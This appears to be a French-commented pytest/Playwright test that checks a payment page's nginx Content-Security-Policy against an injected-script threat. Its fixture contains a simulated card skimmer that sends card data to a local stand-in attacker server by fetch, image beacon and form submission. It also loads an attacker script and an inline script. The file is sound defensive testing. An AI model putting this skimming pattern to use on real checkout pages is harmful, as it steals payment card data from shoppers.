"""Menace T18 : script malveillant injecté dans la page de paiement.

Ce test vérifie, dans un vrai navigateur (Chromium), que la CSP servie par
nginx devant le front bloque ce que ferait un script injecté :

- charger un script depuis un autre domaine ;
- exécuter un script inline ;
- envoyer des données volées par fetch, par image ou par formulaire ;
- ouvrir une iframe vers un autre domaine.

Et qu'elle laisse passer ce dont le paiement a besoin : nos propres fichiers
et le SDK Hyperswitch.

La CSP n'est pas recopiée ici : elle est lue dans
infra/nginx/nginx.conf.template, puis les adresses du SDK et de l'API
Hyperswitch sont remplacées comme le fait l'image nginx au démarrage. Si
quelqu'un affaiblit la CSP (ajout de 'unsafe-inline', d'un joker...), le test
échoue.

Trois petits serveurs locaux jouent les trois origines : notre application,
le SDK Hyperswitch et l'attaquant. Le test vérifie aussi que le serveur de
l'attaquant n'a reçu aucune requête.

Lancement : pip install pytest playwright && playwright install chromium,
puis pytest tests-navigateur/ (PW_CHANNEL=msedge pour utiliser Edge).
"""

import http.server
import os
import re
import threading
from pathlib import Path

import pytest
from playwright.sync_api import sync_playwright

RACINE = Path(__file__).resolve().parents[1]
GABARIT_NGINX = RACINE / "infra" / "nginx" / "nginx.conf.template"


def csp_du_front(sdk: str, api: str) -> str:
    """CSP de la page du front (celle qui contient script-src), telle que
    nginx la servira une fois les variables remplacées."""
    texte = GABARIT_NGINX.read_text(encoding="utf-8")
    trouvees = re.findall(r'add_header\s+Content-Security-Policy\s+"([^"]+)"', texte)
    front = [c for c in trouvees if "script-src" in c]
    assert len(front) == 1, "CSP du front introuvable dans nginx.conf.template"
    return (front[0]
            .replace("${HYPERSWITCH_SDK_URL}", sdk)
            .replace("${HYPERSWITCH_API_URL}", api))


class _Origine:
    """Serveur HTTP local qui sert des pages fixes et note chaque requête."""

    def __init__(self, pages: dict[str, tuple[str, str]], entetes=None):
        self.requetes: list[str] = []
        self.pages = pages
        self.entetes = entetes or {}
        origine = self

        class Gestionnaire(http.server.BaseHTTPRequestHandler):
            def _repondre(self):
                origine.requetes.append(f"{self.command} {self.path}")
                chemin = self.path.split("?")[0]
                type_mime, corps = origine.pages.get(chemin, ("text/plain", "ok"))
                self.send_response(200)
                self.send_header("Content-Type", f"{type_mime}; charset=utf-8")
                for nom, valeur in origine.entetes.items():
                    self.send_header(nom, valeur)
                self.send_header("Access-Control-Allow-Origin", "*")
                self.end_headers()
                self.wfile.write(corps.encode())

            do_GET = do_POST = _repondre

            def log_message(self, *args):
                pass

        self.serveur = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Gestionnaire)
        self.url = f"http://127.0.0.1:{self.serveur.server_port}"
        threading.Thread(target=self.serveur.serve_forever, daemon=True).start()

    def arreter(self):
        self.serveur.shutdown()


@pytest.fixture
def origines():
    attaquant = _Origine({
        "/vol.js": ("application/javascript", "window.scriptAttaquant = true;"),
    })
    sdk = _Origine({
        "/HyperLoader.js": ("application/javascript", "window.sdkCharge = true;"),
    })
    api = _Origine({})
    a = attaquant.url
    page_paiement = f"""<!doctype html>
<html><head>
<script src="/garde.js"></script>
<script src="/app.js"></script>
<script src="{sdk.url}/HyperLoader.js"></script>
<script src="{a}/vol.js"></script>
<script>window.scriptInline = true;</script>
</head><body>
<form id="f" method="post" action="{a}/vol-formulaire">
<input name="carte" value="4242"></form>
<iframe src="{a}/cadre"></iframe>
</body></html>"""
    garde = """window.violations = [];
document.addEventListener("securitypolicyviolation", function (e) {
  window.violations.push(e.effectiveDirective + " " + e.blockedURI);
});"""
    vol = f"""window.appCharge = true;
window.addEventListener("load", function () {{
  fetch("{a}/vol-fetch?carte=4242").catch(function () {{}});
  new Image().src = "{a}/vol-image?carte=4242";
  try {{ document.getElementById("f").submit(); }} catch (e) {{}}
}});
fetch("{api.url}/payments").catch(function () {{}});"""
    app = _Origine(
        {
            "/paiement": ("text/html", page_paiement),
            "/garde.js": ("application/javascript", garde),
            "/app.js": ("application/javascript", vol),
        },
        entetes={"Content-Security-Policy": csp_du_front(sdk.url, api.url)},
    )
    yield {"app": app, "sdk": sdk, "api": api, "attaquant": attaquant}
    for o in (app, sdk, api, attaquant):
        o.arreter()


def test_t18_csp_du_front_sans_affaiblissement():
    csp = csp_du_front("https://sdk.exemple", "https://api.exemple")
    directives = dict(
        (d.split()[0], d.split()[1:]) for d in csp.split(";") if d.strip()
    )
    for nom in ("script-src", "connect-src", "frame-src", "default-src"):
        valeurs = directives.get(nom, [])
        assert "'unsafe-inline'" not in valeurs, nom
        assert "'unsafe-eval'" not in valeurs, nom
        for joker in ("*", "http:", "https:"):
            assert joker not in valeurs, nom
    assert directives["object-src"] == ["'none'"]
    assert directives["frame-ancestors"] == ["'none'"]
    assert directives["form-action"] == ["'self'"]


def test_t18_script_injecte_bloque_par_la_csp(origines):
    with sync_playwright() as p:
        canal = os.environ.get("PW_CHANNEL") or None
        navigateur = p.chromium.launch(channel=canal)
        page = navigateur.new_page()
        page.goto(origines["app"].url + "/paiement")
        page.wait_for_timeout(1500)
        etat = page.evaluate("""() => ({
            app: !!window.appCharge,
            sdk: !!window.sdkCharge,
            attaquant: !!window.scriptAttaquant,
            inline: !!window.scriptInline,
            violations: window.violations || [],
        })""")
        navigateur.close()

    # Ce dont le paiement a besoin passe.
    assert etat["app"], "nos propres scripts doivent se charger"
    assert etat["sdk"], "le SDK Hyperswitch doit se charger"
    assert any(r.startswith("GET /payments") for r in origines["api"].requetes), \
        "l'appel à l'API Hyperswitch doit être autorisé"

    # Ce que ferait un script injecté est bloqué.
    assert not etat["attaquant"], "un script d'un autre domaine ne doit pas s'exécuter"
    assert not etat["inline"], "un script inline ne doit pas s'exécuter"
    assert origines["attaquant"].requetes == [], (
        f"l'attaquant a reçu des requêtes : {origines['attaquant'].requetes}"
    )
    bloquees = " ".join(etat["violations"])
    attendues = ("script-src", "connect-src", "img-src", "frame-src", "form-action")
    for directive in attendues:
        assert directive in bloquees, f"pas de violation {directive} : {bloquees}"
